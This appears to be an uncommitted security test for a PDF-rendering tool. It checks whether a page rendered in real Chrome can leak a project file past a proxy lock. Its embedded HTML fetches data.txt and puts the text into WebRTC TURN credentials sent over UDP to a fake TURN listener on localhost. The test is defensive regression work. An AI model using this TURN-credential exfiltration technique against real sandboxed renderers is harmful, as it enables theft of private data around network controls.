// @vitest-environment node
// QA331 (tester, uncommitted): can a page send DATA out of the PDF run through WebRTC TURN credentials (UDP), past the proxy lock? REAL Chrome, REAL UDP canary
// that answers like a TURN server (401 + realm + nonce) so Chrome sends its second, authenticated Allocate request.
import { describe, expect, it } from "vitest";
import dgram from "node:dgram";
import crypto from "node:crypto";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import * as R from "./renderPdf.ts";
const attr = (t, v) => { const pad = (4 - (v.length % 4)) % 4; const h = Buffer.alloc(4); h.writeUInt16BE(t, 0); h.writeUInt16BE(v.length, 2); return Buffer.concat([h, v, Buffer.alloc(pad)]); };
const MAC_CHROME = process.platform === "darwin" && fs.existsSync("/Applications/Google Chrome.app/Contents/MacOS/Google Chrome"); // REAL Chrome, macOS only
describe.skipIf(!MAC_CHROME)("QA331 WebRTC TURN carries page data out", () => {
  it("a page puts a project file's text in the TURN username; a UDP listener on 127.0.0.1 receives it", async () => {
    const tmp = fs.realpathSync.native(fs.mkdtempSync(path.join(os.tmpdir(), "qa331t-")));
    const seen = [];
    const u = dgram.createSocket("udp4");
    u.on("message", (m, ri) => {
      const type = m.readUInt16BE(0);
      const txt = m.toString("latin1");
      seen.push({ type: type.toString(16), len: m.length, hasUser: txt.includes("PROJECT-SECRET-VALUE") });
      if (type === 0x0003 && !txt.includes("PROJECT-SECRET-VALUE")) {
        const body = Buffer.concat([attr(0x0009, Buffer.concat([Buffer.from([0, 0, 4, 1]), Buffer.from("Unauthorized")])), attr(0x0014, Buffer.from("qa")), attr(0x0015, Buffer.from("nonce1234567890"))]);
        const h = Buffer.alloc(20); h.writeUInt16BE(0x0113, 0); h.writeUInt16BE(body.length, 2); m.copy(h, 4, 4, 20);
        u.send(Buffer.concat([h, body]), ri.port, ri.address);
      }
    });
    await new Promise((r) => u.bind(0, "127.0.0.1", r));
    const port = u.address().port;
    const proj = path.join(tmp, "proj"); fs.mkdirSync(proj);
    fs.writeFileSync(path.join(proj, "data.txt"), "PROJECT-SECRET-VALUE");
    fs.writeFileSync(path.join(proj, "a.html"), `<html><body>x<script>
      fetch("data.txt").then(function(r){return r.text();}).then(function(t){
        var pc=new RTCPeerConnection({iceServers:[{urls:"turn:127.0.0.1:${port}?transport=udp",username:t,credential:"c"}]});
        pc.createDataChannel("d"); pc.createOffer().then(function(o){return pc.setLocalDescription(o);});
      });
      var iw=document.createElement('iframe'); iw.src='http://127.0.0.1:1/x'; document.body.append(iw);</script><img src="http://127.0.0.1:1/z.png"></body></html>`);
    const own = path.join(tmp, "own"); fs.mkdirSync(own);
    const r = await R.renderPdf({ file: "a.html" }, { project: proj, projectName: "p", ownRoot: own, protectedHit: () => null, writeBlock: () => null });
    await new Promise((res) => setTimeout(res, 1500));
    u.close();
    console.log("QA331 turn run:", r.isError ? r.text : "ok", JSON.stringify(seen));
    fs.rmSync(tmp, { recursive: true, force: true });
    expect(seen.filter((s) => s.hasUser), "the project text arrived at a UDP listener").toEqual([]);
    expect(seen, "no datagram at all").toEqual([]);
  }, 60_000);
});
